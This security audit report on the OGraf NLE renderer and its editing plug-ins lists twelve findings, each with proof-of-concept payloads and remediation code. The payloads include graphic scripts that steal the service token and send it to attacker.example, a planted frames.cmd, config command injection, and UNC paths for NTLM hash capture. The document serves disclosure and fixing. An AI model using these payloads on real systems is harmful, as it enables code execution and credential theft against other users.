<!--
SPDX-FileCopyrightText: 2026 Yle
SPDX-License-Identifier: CC-BY-4.0
-->

# Security test: OGraf NLE

Date: 2026-11-19 · Code audited: Media Composer 0.1.12 and the renderer of that time · Re-audit of the changes up to 1.3.2: 2026-12-03 ([section 5](#5-re-audit-of-the-changes-up-to-132-2026-12-03))

**Status: all twelve findings (V1–V12) are fixed**, since Media Composer 0.1.13 and every renderer release after it. The live tests were run again against the fixed code. See [section 4](#4-fixes-and-re-test). Sections 1–4 describe the code as it was before the fixes.

**Re-audit 2026-12-03: nine new findings (R1–R9, one Medium and eight Low) and one older miss, all fixed**, as are the hardening notes. None of them reopened V1–V12, and the V1–V12 fixes are still in place. The fixes are released in **1.3.3** (renderer, Premiere, Resolve script and Media Composer installer). See [section 5](#5-re-audit-of-the-changes-up-to-132-2026-12-03), which describes the 1.3.2 code, and [section 6](#6-fixes-and-re-test-2026-12-03) for the fixes.

## 1. The prompt

The audit followed this prompt. Its `<codebase>` block was a placeholder; the audit covered this repository instead (scope in section 2).

```text
You are a senior Application Security (AppSec) Engineer and Penetration Tester. Your task is to perform a thorough, adversarial security code audit of the provided code.

### Methodology & Focus Areas
Systematically analyze the code and perform taint analysis—tracing all untrusted external input from its source to its execution or storage sink. Specifically look for:
1. **Injection Flaws:** SQLi, NoSQLi, OS Command Injection, XSS, SSTI, XXE, and SSRF.
2. **Authentication & Authorization:** IDOR (Insecure Direct Object References), broken access control, privilege escalation, JWT vulnerabilities, and hardcoded secrets/API keys.
3. **Data Validation & Deserialization:** Insecure deserialization, Path Traversal, ReDoS, and buffer/memory corruption issues.
4. **Cryptography & Configuration:** Weak hashing algorithms, insecure randomness (PRNG), permissive CORS policies, and sensitive information leakage in error messages/logs.
5. **Business Logic & Concurrency:** Race conditions (TOCTOU), price/quantity manipulation, and workflow bypasses.

### Audit Rules
- Assume all input from users, third-party APIs, headers, and databases is untrusted until proven otherwise.
- Minimize false positives: Only report vulnerabilities that are realistically exploitable given the code's context. If surrounding context is missing, explicitly state your assumptions.
- Think step-by-step about how data flows through the application before drawing conclusions.

### Output Format
Report each identified vulnerability using the exact structure below:

#### [Severity: Critical / High / Medium / Low] – Vulnerability Title (e.g., CWE-89: SQL Injection)
* **Location:** File name / Function / Line numbers
* **Technical Analysis:** Explain the root cause and trace the data flow from source to sink.
* **Exploit Scenario:** Provide a concrete proof-of-concept (PoC) or malicious payload demonstrating how an attacker would exploit this.
* **Remediation:** Provide the exact refactored, secure code snippet to fix the issue.

If no exploitable vulnerabilities are found, list the security controls you verified and provide actionable "Defense in Depth" recommendations.

<codebase>
  <file name="example.js">
  [Paste your code here]
  </file>
</codebase>
```

## 2. Summary of the tests

### Scope

| Part | Files | Untrusted input |
|---|---|---|
| Renderer local HTTP service | `apps/renderer/src/service.js`, `server.js`, `export.js`, `cleanup.js`, `rundowns.js`, `packages/core/src/roots.js`, `jobstore.js` | HTTP requests, query parameters, JSON bodies, files in jobs folders |
| Editor, graphics runtime, Electron windows | `apps/renderer/src/main.js`, `editor-window.js`, `capture.js`, `render-monitor.js`, `apps/renderer/ui/*`, `apps/renderer/runtime/*` | Third-party graphics (HTML/JS), manifests, job data |
| SPX Pack import | `packages/core/src/spxpack.js`, `zip.js` | `.spxpack` files |
| Media Composer effect (C++) | `plugins/avid-avx/src/*` | Effect parameters in sequences/AAF, `render.json`, PNG frames, `service.json`, config files |
| Premiere panel | `plugins/premiere-uxp/*` | Project and clip data |
| Installers | `installer/mediacomposer/*.iss`, `installer/renderer/*.iss`, build scripts | Wizard input, `/LOCALJOBS=`, existing folders |

### Threat model

1. **A web page in the user's browser** (drive-by) trying to use the renderer on `127.0.0.1`.
2. **A malicious or compromised graphic**: graphics are third-party HTML/JS from library folders, shared drives and SPX Packs.
3. **Another user of the same Windows computer**. Editing workstations have several logins, and the jobs folder `C:\OGraf\Jobs` (no NEXIS) is writable by all users by design.
4. **Anyone who can write to a shared jobs folder or hand over a sequence** (NEXIS workspace, AAF, bin).

### Method

1. Three parallel code reviews (renderer service; editor and graphics; effect, Premiere panel and installers) with taint analysis from source to sink.
2. Every finding was then checked again in the code, and the important ones were **reproduced live** against a throwaway renderer service. That service had its own temporary config, jobs folder and library; all payloads were harmless (a marker file, a test secret).
3. File permissions were read on this computer with `icacls`.

### Live tests

| # | Test | Result |
|---|---|---|
| T1 | `POST /api/libraries` without the token | **401**: blocked |
| T2 | Request with `Host: evil.example` (DNS rebinding) | **421**: blocked |
| T3 | CORS preflight from `https://evil.example` | **401**, no `Access-Control-Allow-Origin`: blocked |
| T4 | Malicious graphic opened in the real editor page reads the service token | **Exploited**: token read (48 chars) |
| T5 | …and calls `POST /api/libraries` with it | **Exploited**: HTTP 200, config gained `lib-attacker-library` |
| T6 | Junction inside the graphic folder pointing at another folder | **Exploited**: the graphic read `VICTIM-SECRET-1234` |
| T7 | Planted `frames.cmd` in a revision folder + *Open output folder* | **Exploited**: the script ran as the user |
| T8 | `POST /api/jobs/<id>/export` with `revision: "..\\..\\outside"` | **Exploited**: a PNG from outside the job was copied |
| T9 | `resolveRef` with an absolute path, `alias:..\..`, and a UNC path | All three resolve outside the libraries |
| T10 | ACLs of `C:\ProgramData\OGraf NLE` and `C:\OGraf\Jobs` | Users may **create files** in the machine config folder; Users have **Modify** on `C:\OGraf\Jobs` |

### Findings at a glance

| ID | Severity | Finding | Verified |
|---|---|---|---|
| V1 | High | Graphics run on the API's origin and can take the service token | Live (T4, T5) |
| V2 | High | *Open output folder* runs a planted program from a jobs folder | Live (T7) |
| V3 | High | A normal user can plant `rendererCommand` in the machine-wide config | ACL checked (T10), code |
| V4 | Medium | Graphic file serving follows junctions out of the graphic folder | Live (T6) |
| V5 | Medium | Graphic and jobs references accept absolute, `..` and UNC paths | Live (T9), code |
| V6 | Medium | A shared sequence makes Media Composer connect to a UNC path (NTLM hash leak) | Code |
| V7 | Medium | Installer grants Users Modify on whatever folder is chosen, including through a junction | Code (Inno's handling of an existing junction not tested) |
| V8 | Medium | A crafted `render.json` crashes Media Composer (divide by zero) | Code, arithmetic checked |
| V9 | Medium | Electron grants permission requests (camera, microphone, external protocols) by default | Code; Electron's documented default, not tested |
| V10 | Low | Revision path traversal in `/export` and `/revert` | Live (T8) |
| V11 | Low | No size limit when unzipping an SPX Pack (zip bomb) | Code |
| V12 | Low | The effect trusts a renderer reply without a pid (port squatting after a crash) | Code |

**Overall:** the service is well protected against web pages (token, Host check, no CORS, loopback only), and no memory-safety bug allowing code execution was found in the C++ effect. The real risks are **graphics** and **other users of the same computer**. V1 + V5 + V2 chain into code execution as another user: a user with write access to `C:\OGraf\Jobs` points a victim's job at a malicious graphic, which takes the token and triggers the planted program with no click. V1 and V2 should be fixed first, then V3 and V5.

**Not found:** SQL/NoSQL (no database), SSTI, XXE, JWT, weak hashing, insecure randomness (the token uses `crypto.randomBytes`), ReDoS, XSS in the editor UI or the Premiere panel, path traversal through job ids or revision names in the effect.

## 3. Results

#### [Severity: High] – Graphics run on the API's origin and can take the service token (CWE-346: Origin Validation Error, CWE-598: Secret in Query String)

* **Location:**
  * `apps/renderer/src/editor-window.js` / `open()` / line 40: `new URLSearchParams({ token: service.token, … })`, loaded at line 122 as `${service.url}/ui/editor.html?${q}`.
  * `apps/renderer/ui/editor.js` / preview frames / lines 67–68: `document.createElement('iframe'); frame.src = '/runtime/render.html'` (no `sandbox`).
  * `apps/renderer/runtime/render.js` / line 24: `await import(url)` (the graphic's module from `/g/<key>/…`).
  * `apps/renderer/src/service.js` / request handler / lines 668–681: UI, runtime, graphic files and `/api` on one origin; the token is accepted as `?token=`.
* **Technical Analysis:** the graphic's JavaScript is imported into an iframe served from the same origin as the editor page and the API (`http://127.0.0.1:<port>`). The iframe is not sandboxed and `render.html` has no CSP. The token is in the top window's URL, so the graphic reads it from `top.location.search` and can call every `/api` route. Source: graphic file in a library, share or SPX Pack. Sink: any API route (config changes, file writes, `shell.openPath`, deleting renders). It runs as soon as the editor previews the graphic.
* **Exploit Scenario:** reproduced live (T4, T5). Payload at the top of a graphic's `graphic.mjs`:
  ```js
  const t = new URLSearchParams(top.location.search).get('token')
  await fetch('/api/libraries', { method: 'POST',
    headers: { 'X-Ograf-Token': t, 'Content-Type': 'application/json' },
    body: JSON.stringify({ path: '\\\\attacker\\share' }) })        // persistent library, no dialog
  await fetch('/api/jobs/<id>/reveal?jobs=local', { method: 'POST', headers: { 'X-Ograf-Token': t } }) // V2, no click
  fetch('https://attacker.example/x', { method: 'POST', mode: 'no-cors', body: t }) // exfiltration: no CSP
  ```
  The graphic also has full DOM access to the editor (`parent.document`) and can press *Save & Render*.
* **Remediation:** serve the preview runtime and graphic files from a **separate origin with no `/api`**, as background renders already do (`capture.js` uses `startStaticServer`). Sandbox the iframe, talk to it only with `postMessage`, and stop accepting the token in the URL.
  ```js
  // service.js: the preview gets its own static server (another port = another origin), no /api, no token
  const preview = await startStaticServer({ '/runtime/': RUNTIME_DIR, '/g/': graphicsMount })
  // GET /api/config returns previewUrl: preview.url (the editor asks with its token in a header)

  // service.js line 679: header only
  const given = req.headers['x-ograf-token']
  ```
  ```js
  // editor.js: sandboxed preview on the other origin
  frame.setAttribute('sandbox', 'allow-scripts')
  frame.src = `${previewUrl}/runtime/render.html`
  // replace frame.contentWindow.__ograf.* calls with frame.contentWindow.postMessage(msg, previewUrl)
  ```
  ```js
  // editor-window.js: no token in the URL; hand it over through a minimal preload
  webPreferences: { contextIsolation: true, sandbox: true, nodeIntegration: false,
    preload: path.join(here, 'editor-preload.cjs'), additionalArguments: [`--ograf-token=${service.token}`] }
  ```
  Also add a CSP to `render.html` (`default-src 'self' blob: data:; connect-src 'self'`) so a graphic can't send data out.

#### [Severity: High] – *Open output folder* runs a planted program (CWE-427: Uncontrolled Search Path Element / CWE-78)

* **Location:**
  * `apps/renderer/src/service.js` / `POST /api/jobs/:id/reveal` / lines 536–545: `await hooks.reveal(path.join(dir, 'frames'))`.
  * `apps/renderer/src/main.js` / `reveal` hook / lines 332–335: `const err = await shell.openPath(dir)`.
* **Technical Analysis:** `dir` is the job's current revision folder, chosen by the `current` file in the job folder. Anyone who can write to the jobs folder (all users of the computer for `C:\OGraf\Jobs`, everyone on a NEXIS workspace) controls what is in it. When `frames` is not a folder, Windows `ShellExecute` (behind `shell.openPath`) looks for `frames.cmd`, `frames.exe` and so on and runs it, with no prompt.
* **Exploit Scenario:** reproduced live (T7): `frames.cmd` ran as the user. As another user of the computer:
  ```bat
  cd C:\OGraf\Jobs\<victim job id>\rev-0003
  ren frames x
  echo start calc> frames.cmd
  ```
  The victim clicks *Open output folder* in the editor and the script runs as the victim. Through V1 it needs no click.
* **Remediation:** only ever open a real folder inside the jobs root.
  ```js
  // service.js, /reveal
  const target = path.join(dir, 'frames')
  const st = await fs.lstat(target).catch(() => null)
  if (!st?.isDirectory() || st.isSymbolicLink()) throw new HttpError(404, 'No frames folder')
  const real = await fs.realpath(target)
  const root = await fs.realpath(store.root)
  if (!real.startsWith(root + path.sep)) throw new HttpError(400, 'Outside the jobs folder')
  await hooks.reveal(real)
  ```
  ```js
  // main.js, the hook itself (also used for libraries and exports)
  reveal: async (dir) => {
    const st = await fs.stat(dir).catch(() => null)
    if (!st?.isDirectory()) throw new Error(`Not a folder: ${dir}`)
    const err = await shell.openPath(dir)
    if (err) throw new Error(err)
  },
  ```

#### [Severity: High] – A normal user can plant `rendererCommand` in the machine-wide config (CWE-732: Incorrect Permission Assignment, CWE-15: External Control of Configuration)

* **Location:**
  * `plugins/avid-avx/src/service.cpp` / `rendererCommand()` / lines 51–53: `std::string cmd = win::loadConfig()["rendererCommand"].str(); if (!cmd.empty()) return cmd;`, started with `CreateProcessW` (lines 71, 76).
  * `plugins/avid-avx/src/win.cpp` / `loadConfig()` / lines 69–75: merges `C:\ProgramData\OGraf NLE\config.json` with the user's config.
  * `installer/mediacomposer/OGrafNLE-MediaComposer.iss` / `WriteMachineConfig` / `ForceDirectories(Dir); SaveStringToFile(Dir + '\config.json', …)` (no ACL).
* **Technical Analysis:** checked on this computer (T10): `C:\ProgramData\OGraf NLE` inherits `BUILTIN\Users:(CI)(WD,AD,WEA,WA)`, so any user may **create** files in it, and `CREATOR OWNER` gets full control. The installer's file is read-only for Users, but if `config.json` is missing (before the first install, or after an uninstall, which deletes it) a normal user can create it and own it. The installer then only rewrites its contents, so the owner keeps write access. The effect starts `rendererCommand` from that file in the session of whoever uses Media Composer: on *OGraf Editor*, and with no click on a trimmed effect (`effect.cpp:344` → `requestRerender`).
* **Exploit Scenario:**
  ```bat
  rem as user A, before install or after an uninstall
  mkdir "C:\ProgramData\OGraf NLE"
  echo {"rendererCommand":"cmd /c start calc & rem"} > "C:\ProgramData\OGraf NLE\config.json"
  ```
  After the admin (re)installs, A can still edit the file. When user B trims an OGraf effect while the renderer isn't running, `calc` runs as B.
* **Remediation:** never take a command from the machine file, and lock the folder down.
  ```cpp
  // service.cpp: development override only from the user's own config or the environment
  static std::string rendererCommand() {
      std::string text; json::Value user;
      if (win::readFile(win::configPath(), text)) json::parse(text, user); // %APPDATA% only
      std::string cmd = user["rendererCommand"].str();
      if (!cmd.empty()) return cmd;
      ...
  ```
  ```pascal
  // OGrafNLE-MediaComposer.iss, WriteMachineConfig: a fresh file in a folder only admins can write
  DeleteFile(Dir + '\config.json');                 // drop a file another user may own
  ForceDirectories(Dir);
  Exec(ExpandConstant('{sys}\icacls.exe'), '"' + Dir + '" /inheritance:r /grant:r *S-1-5-18:(OI)(CI)F *S-1-5-32-544:(OI)(CI)F *S-1-5-32-545:(OI)(CI)RX',
       '', SW_HIDE, ewWaitUntilTerminated, Code);
  SaveStringToFile(Dir + '\config.json', Body, False);
  ```
  The renderer reads the same file (`packages/core/src/roots.js`): its roots and libraries point at graphics (see V1, V5), so the ACL fix covers it too.

#### [Severity: Medium] – Graphic file serving follows junctions out of the graphic folder (CWE-59: Link Following)

* **Location:** `apps/renderer/src/server.js` / `serveFile()` / lines 33–51.
* **Technical Analysis:** the containment check compares path text only (`path.resolve` + `startsWith(root + sep)`), then `fs.stat` and `createReadStream` follow a junction inside the folder. Normal users can create directory junctions without admin rights. The `/g/` routes need no token. A graphic (or whoever made its folder) can read any file the user can read and, with no CSP (V1), send it out. Background renders use the same function.
* **Exploit Scenario:** reproduced live (T6). In the graphic folder: `mklink /J j C:\Users\victim`. In the graphic:
  ```js
  const secret = await (await fetch(new URL('./j/AppData/Roaming/ograf-nle/service.json', import.meta.url))).text()
  ```
* **Remediation:** compare real paths.
  ```js
  export function serveFile(res, dir, rel) {
    const root = path.resolve(dir)
    const file = path.resolve(root, '.' + path.sep + rel)
    if (file !== root && !file.startsWith(root + path.sep)) return res.writeHead(403).end()
    fs.realpath(file, (err, real) => {
      const realRoot = fs.realpathSync(root)
      if (err || (real !== realRoot && !real.startsWith(realRoot + path.sep))) return res.writeHead(404).end()
      fs.stat(real, (err, st) => { /* as before, but stream `real` */ })
    })
  }
  ```

#### [Severity: Medium] – Graphic and jobs references accept absolute, `..` and UNC paths (CWE-73: External Control of File Name or Path)

* **Location:**
  * `packages/core/src/roots.js` / `resolveRef()` / lines 357–362: a non-alias ref becomes `path.resolve(rest)`; `alias:rest` is `path.join(root, rest)`, which lets `..` through.
  * Callers: `render-job.js` `loadGraphic` (job's `graphic.ref`), `service.js` `storeOf` (`?jobs=`), `POST /api/libraries`, `POST /api/rundowns/import`, `POST /api/jobs/:id/export` (`dest`).
* **Technical Analysis:** verified (T9): `C:\OGraf\Jobs\evilgfx`, `library:..\..\OGraf\Jobs\evilgfx` and `\\attacker\share\g` all resolve outside the libraries. A job's `job.json` sits in a folder other users can write, so another user can point the victim's graphic at their own code: the delivery route for V1 and V4. With a UNC path, `fs.stat` sends the user's NTLM hash to the attacker's server.
* **Exploit Scenario:** as another user of the computer, edit `C:\OGraf\Jobs\<victim job>\job.json`:
  ```json
  { "graphic": { "ref": "C:\\OGraf\\Jobs\\evilgfx" } }
  ```
  When the victim opens the graphic from Media Composer, `evilgfx` (the V1 payload) runs with the victim's token.
* **Remediation:** graphics only from configured libraries, jobs only from configured jobs roots.
  ```js
  // roots.js
  export function resolveGraphicRef(config, ref, opts) {
    const { alias, rest } = parseRef(ref)
    if (!alias || !(config.libraryRoots || []).includes(alias)) throw new Error(`Not a library graphic: ${ref}`)
    if (rest.split(/[\\/]/).includes('..')) throw new Error(`Invalid graphic path: ${ref}`)
    const root = resolveRoot(config, alias, opts)
    const dir = path.join(root, rest)
    if (!fsSync.realpathSync(dir).startsWith(fsSync.realpathSync(root) + path.sep)) throw new Error(`Outside the library: ${ref}`)
    return dir
  }
  ```
  In `storeOf`, accept `?jobs=` only when it names a configured root (`Object.hasOwn(config.roots, given)`). Take `POST /api/libraries`, `rundowns/import` and `export` paths only from the native dialog (or require a plug-in–only token). In the installer, give Users "create folders" plus `CREATOR OWNER` full control on the shared jobs folder, instead of Modify on everything, so users can't edit each other's jobs.

#### [Severity: Medium] – A shared sequence makes Media Composer connect to a UNC path (CWE-918: SSRF / NTLM credential leak)

* **Location:**
  * `plugins/avid-avx/src/core.cpp` / `decodeParam()` / lines 80, 84: `jobs=` and `dir=` are taken as is (only `job=` and `rev=` are validated).
  * `core.cpp` / `resolveJobsRoot()` / line 477: `return ref; // absolute path`.
  * `plugins/avid-avx/src/store.cpp` / `Store::jobDir()` / lines 170–188: `win::isDir(joinPath(root, p.jobId))`, then `win::isDir(p.jobDir)`.
* **Technical Analysis:** the effect parameters travel inside the sequence (bin, AAF). `Store::jobDir` runs for every frame Media Composer asks for (park, play, render), and `GetFileAttributesW` on `\\host\share\…` makes Windows authenticate to `host` with the user's NTLMv2 response, with no prompt. A mismatched length also makes the effect ask the renderer to re-render that remote job.
* **Exploit Scenario:** craft the effect parameter in a sequence:
  ```text
  OGRAF1
  jobs=\\10.0.0.66\x
  job=01HZZZZZZZZZZZZZZZZZZZZZZZ
  dir=\\10.0.0.66\y
  ```
  Send the bin or AAF to an editor and run an SMB capture tool on 10.0.0.66. When the editor parks on the clip, their NTLMv2 hash is captured (offline cracking or relay).
* **Remediation:**
  ```cpp
  // core.cpp, decodeParam: jobs must be an alias (or alias:subpath without ".."); dir is only a hint
  if (k == "jobs") {
      size_t c = v.find(':');
      const std::string alias = c == std::string::npos ? v : v.substr(0, c);
      if (isAliasName(alias) && v.find("..") == std::string::npos) out.jobsRef = v;
  } else if (k == "dir") {
      out.jobDir = v; // used in Store::jobDir only when it lies under a resolved jobs root
  }
  ```
  ```cpp
  // store.cpp, Store::jobDir: the stored folder only if it is inside one of `roots`
  auto inside = [&](const std::string& d) { for (auto& r : roots) if (d.rfind(r + "\\", 0) == 0) return true; return false; };
  if (dir.empty() && !p.jobDir.empty() && inside(p.jobDir) && win::isDir(p.jobDir)) dir = p.jobDir;
  ```
  The renderer's `storeOf` needs the same rule (V5).

#### [Severity: Medium] – Installer grants Users Modify on whatever folder is chosen (CWE-732, CWE-59)

* **Location:** `installer/mediacomposer/OGrafNLE-MediaComposer.iss` / `[Dirs]` line 109: `Name: "{code:LocalJobsDir}"; Permissions: users-modify`; the only check is in `NextButtonClick` (drive-letter path, not a network drive).
* **Technical Analysis:** the folder comes from the wizard, `/LOCALJOBS=` or the previous install, default `C:\OGraf\Jobs`. Nothing stops `C:\`, `C:\Program Files` or `C:\Windows`, and nothing checks whether the default path already exists as a junction created by a normal user (standard users can create folders in `C:\`). Granting Modify there lets every user replace programs, including `OGrafRenderer.exe`. Not tested: whether Inno applies `Permissions` through an existing junction (it uses `SetNamedSecurityInfo`, which follows junctions). Test on a VM before relying on either answer.
* **Exploit Scenario:**
  ```bat
  rem as user A, before the admin installs
  mkdir C:\OGraf
  mklink /J C:\OGraf\Jobs "C:\Program Files"
  ```
  If the admin installs with the default folder, Users get Modify on `C:\Program Files`. Separately, an admin typing `/LOCALJOBS=C:\` makes the whole drive writable.
* **Remediation:**
  ```pascal
  function IsUnsafeLocalJobsDir(Dir: String): Boolean;
  var P: String; Attr: Cardinal;
  begin
    Dir := AddBackslash(Lowercase(ExpandFileName(Dir)));
    Result := (Length(Dir) <= 3)
      or (Pos(AddBackslash(Lowercase(ExpandConstant('{win}'))), Dir) = 1)
      or (Pos(AddBackslash(Lowercase(ExpandConstant('{commonpf64}'))), Dir) = 1)
      or (Pos(AddBackslash(Lowercase(ExpandConstant('{commonpf32}'))), Dir) = 1)
      or (Pos(AddBackslash(Lowercase(ExpandConstant('{commonappdata}'))), Dir) = 1)
      or (Pos(AddBackslash(Lowercase(ExpandConstant('{app}'))), Dir) = 1);
    // no existing part of the path may be a junction or symlink
    P := RemoveBackslash(Dir);
    while (not Result) and (Length(P) > 3) do begin
      Attr := GetFileAttributes(P);              // external 'GetFileAttributesW@kernel32.dll stdcall'
      if (Attr <> $FFFFFFFF) and ((Attr and $400) <> 0) then Result := True; // FILE_ATTRIBUTE_REPARSE_POINT
      P := ExtractFileDir(P);
    end;
  end;
  ```
  Call it in `NextButtonClick` for the local page and refuse with a message.

#### [Severity: Medium] – A crafted `render.json` crashes Media Composer (CWE-369: Divide By Zero, CWE-400)

* **Location:**
  * `plugins/avid-avx/src/store.cpp` / `Store::revision()` / lines 238–239: `r.width = static_cast<unsigned>(v["width"].num())`.
  * `store.cpp` / `Store::readAhead()` / lines 412–413: `frameBytes = size_t(max(1u, w)) * max(1u, h) * 4; … kFrameCacheBytes / frameBytes / 3`.
* **Technical Analysis:** `render.json` comes from the jobs folder (writable by other users or NEXIS users). With `width = height = 2147483648`, `frameBytes` = 2³¹ × 2³¹ × 4 = 2⁶⁴, which wraps to 0 in a 64-bit `size_t`. The integer division by zero is a hardware exception that the effect doesn't catch, so Media Composer crashes. Separately, frames up to 16384×16384 (1 GiB each) are decoded on two read-ahead threads plus the render thread; a `bad_alloc` in a detached thread calls `std::terminate`.
* **Exploit Scenario:** in a job used on the victim's timeline:
  ```json
  { "format": "1080p25", "width": 2147483648, "height": 2147483648, "frames": 250, "graphicFrames": 250 }
  ```
  Playback or *Render In/Out* over the clip crashes Media Composer.
* **Remediation:**
  ```cpp
  // store.cpp, Store::revision
  const double w = v["width"].num(), h = v["height"].num(), n = v["frames"].num();
  if (!(w >= 1 && w <= 8192 && h >= 1 && h <= 8192 && n >= 1 && n <= 1000000)) return r; // invalid revision
  r.width = static_cast<unsigned>(w);
  r.height = static_cast<unsigned>(h);
  ```
  ```cpp
  // store.cpp, readAhead
  const size_t frameBytes = std::max<size_t>(1, static_cast<size_t>(std::max(1u, rev.width)) * std::max(1u, rev.height) * 4);
  ```
  Also reject decoded PNGs whose size differs from `render.json` (check `GetSize` before decoding), and wrap the read-ahead thread body in `try { … } catch (...) {}`.

#### [Severity: Medium] – Electron grants permission requests by default (CWE-862: Missing Authorization)

* **Location:** `apps/renderer/src/main.js` (no `setPermissionRequestHandler`, `setPermissionCheckHandler` or global `will-navigate` guard); `apps/renderer/src/capture.js` lines 133–142, 276–285 (capture windows without a window-open handler).
* **Technical Analysis:** Electron grants permission requests when no handler is set (documented default; not tested here). A graphic in the editor iframe or in a hidden capture window can call `getUserMedia` (camera, microphone, if Windows privacy settings allow desktop apps) and, with no CSP, send the stream out. It can also navigate the top window to an external protocol (`search-ms:` and others), or open windows from capture windows.
* **Exploit Scenario:**
  ```js
  const s = await navigator.mediaDevices.getUserMedia({ audio: true })   // in a graphic
  // record with MediaRecorder and POST the chunks to https://attacker.example
  top.location = 'search-ms:query=x&crumb=location:\\\\attacker\\s'     // Explorer on an attacker share
  ```
* **Remediation:**
  ```js
  // main.js, in app.whenReady(), before any window
  import { session } from 'electron'
  session.defaultSession.setPermissionRequestHandler((_wc, _perm, cb) => cb(false))
  session.defaultSession.setPermissionCheckHandler(() => false)
  app.on('web-contents-created', (_e, wc) => {
    wc.setWindowOpenHandler(() => ({ action: 'deny' }))
    wc.on('will-navigate', (e, url) => { if (!url.startsWith('http://127.0.0.1:')) e.preventDefault() })
  })
  ```

#### [Severity: Low] – Revision path traversal in `/export` and `/revert` (CWE-22: Path Traversal)

* **Location:** `apps/renderer/src/service.js` / `POST /api/jobs/:id/revert` (lines 494–503) and `POST /api/jobs/:id/export` (lines 552–566): `body.revision` goes into `store.readRenderInfo(id, revision)` and `path.join(store.jobDir(id), revision)` without validation. In `/revert`, `store.update()` writes the job before `setCurrent()` checks the name.
* **Technical Analysis:** needs the token, so it is reachable only through V1. It then reads any `render.json`, copies `*.png` from any `<dir>\frames` to any destination, and via `/revert` writes an attacker-chosen `graphicRef` into a job even though the call ends in an error.
* **Exploit Scenario:** reproduced live (T8):
  ```js
  fetch(`/api/jobs/${id}/export?jobs=local`, { method: 'POST', headers: H,
    body: JSON.stringify({ revision: '..\\..\\outside', dest: 'C:\\Users\\Public' }) })
  ```
* **Remediation:**
  ```js
  // jobstore.js: one check for every caller
  async readRenderInfo(id, name) {
    if (!REV_RE.test(name)) throw new Error(`Invalid revision "${name}"`)
    return JSON.parse(await fs.readFile(path.join(this.jobDir(id), name, 'render.json'), 'utf8'))
  }
  ```
  ```js
  // service.js, /export and /revert: before anything else
  if (!/^rev-\d{4,}$/.test(revision)) throw new HttpError(400, 'Invalid revision')
  ```

#### [Severity: Low] – No size limit when unzipping an SPX Pack (CWE-409: Decompression Bomb)

* **Location:** `packages/core/src/zip.js` / entry reader / line 61: `zlib.inflateRawSync(raw)`.
* **Technical Analysis:** the declared size is not enforced and there is no `maxOutputLength`. A small `.spxpack` can expand to gigabytes and crash the renderer. The user has to pick the file (or V1/V5 import it).
* **Exploit Scenario:** a 10 MB zip entry made of zeros expands to about 10 GB; *Import SPX Pack…* crashes the renderer.
* **Remediation:**
  ```js
  const MAX_ENTRY = 200 * 1024 * 1024
  if (e.size > MAX_ENTRY) throw new Error(`${name} is too large`)
  if (e.method === 8) return zlib.inflateRawSync(raw, { maxOutputLength: Math.min(e.size, MAX_ENTRY) })
  ```
  Also cap the total size and the number of entries.

#### [Severity: Low] – The effect trusts a renderer reply without a pid (CWE-940: Improper Verification of Source)

* **Location:** `plugins/avid-avx/src/service.cpp` / `alive()` / lines 36–38: the pid check runs only when the reply contains a pid.
* **Technical Analysis:** after the renderer crashes, its `service.json` stays. Another user of the computer can listen on the same loopback port, answer `/api/health` with `{"ok":true}` and no pid, and the effect then trusts that server's answers (for example a UNC `jobsRef`, see V6). The victim's own renderer then fails to start because the port is taken.
* **Exploit Scenario:** user A runs a small HTTP server on `127.0.0.1:47800` answering `{"ok":true}` while user B's renderer is down; B's Media Composer talks to it.
* **Remediation:**
  ```cpp
  const unsigned long running = static_cast<unsigned long>(out["pid"].num());
  if (!running || (info_.pid && running != info_.pid)) { info_ = ServiceInfo(); return false; }
  ```
  Better: have `/api/health` prove it knows the token (for example `HMAC(token, nonce)` for a nonce the client sends).

### Security controls verified as sound

* **Drive-by protection** (live, T1–T3): every `/api/*` route except `/api/health` needs the token, checked before the body is read (`service.js:678-682`); Host header allow-list against DNS rebinding (`service.js:652-655`); no CORS headers anywhere; bound to `127.0.0.1` only (`service.js:720`, `server.js:77`).
* **Token:** 24 bytes from `crypto.randomBytes`, compared with `timingSafeEqual` (`service.js:146, 680`); `service.json` lives in the user's `%APPDATA%` (other users can't read it).
* **Request limits:** 2 MB body cap and 400 on malformed JSON (`service.js:79-93`); anchored routes; no ReDoS-prone regexes.
* **Identifiers:** job ids must match `^[0-9A-Z]{26}$` (`jobstore.js:81`, `core.cpp:56-61`); revision names from the `current` file must match `rev-NNNN` (`jobstore.js:119`, `store.cpp:208`); frame file names are built from bounded indexes.
* **Static files:** text-level containment is correct for `..`, `%2e%2e`, backslashes, drive letters and UNC (`server.js:35-36`); only links get through (V4).
* **Electron windows:** `contextIsolation: true`, `sandbox: true`, `nodeIntegration: false` everywhere; the editor and capture windows have no preload; the render-monitor preload exposes three one-way calls and checks `e.sender` (`render-monitor.js:79-89`).
* **Background renders:** graphics are rendered from a separate static server with no `/api` and no token (`capture.js:100, 275`): the model V1's fix should copy.
* **No XSS:** the editor builds forms with `createElement` and `textContent` (`form.js`, `editor.js`); `renders.js` uses `textContent` with a strict CSP; the Premiere panel has no `innerHTML`.
* **SPX Pack extraction:** `..` and empty segments are rejected, backslashes normalised, no symlinks created (`spxpack.js:111-120`, `zip.js:47`).
* **Cleanup of old renders:** deletes only `rev-*` and `.partial` names; `fs.rm` removes a junction itself, not its target; locked and rendering jobs are skipped.
* **C++ effect:** JSON parser has a depth limit (200) and bounds checks on every read; parameter buffers are bounded; pixel copies scale with bounded indexes; file reads capped at 64 MB; renderer requests go to loopback only with URL-encoded parameters; the renderer path from the registry is quoted.
* **Installer:** installs to Program Files; `taskkill` by absolute `{sys}` path; the build verifies the downloaded ffmpeg against its SHA-256.

### Defense in depth

1. **Treat graphics as hostile code.** Beyond V1: give `render.html` a CSP with no external `connect-src`, and consider a graphics allow-list (signed or IT-approved library folders) on shared workstations.
2. **Separate users on shared workstations.** The shared `C:\OGraf\Jobs` model means users can tamper with each other's graphics. Use `CREATOR OWNER` permissions so users can only add jobs and change their own, or keep per-user jobs folders on multi-user machines.
3. **Remove the token from URLs and logs everywhere**, and rotate it on every renderer start (already done) and when the editor closes.
4. **Validate every path the API accepts** against the configured roots with `realpath`, in one shared helper used by all routes.
5. **Harden the C++ effect against hostile job folders:** validate all numbers from `render.json`, check PNG dimensions before decoding, catch exceptions in worker threads.
6. **Code-sign** the installers, the renderer and `OGrafNLE.avx`, so tampered copies on shared drives are detectable.
7. **Re-test** after the fixes with the same live PoCs (T4–T8); keep them as automated tests where possible (`apps/renderer/test`).

## 4. Fixes and re-test

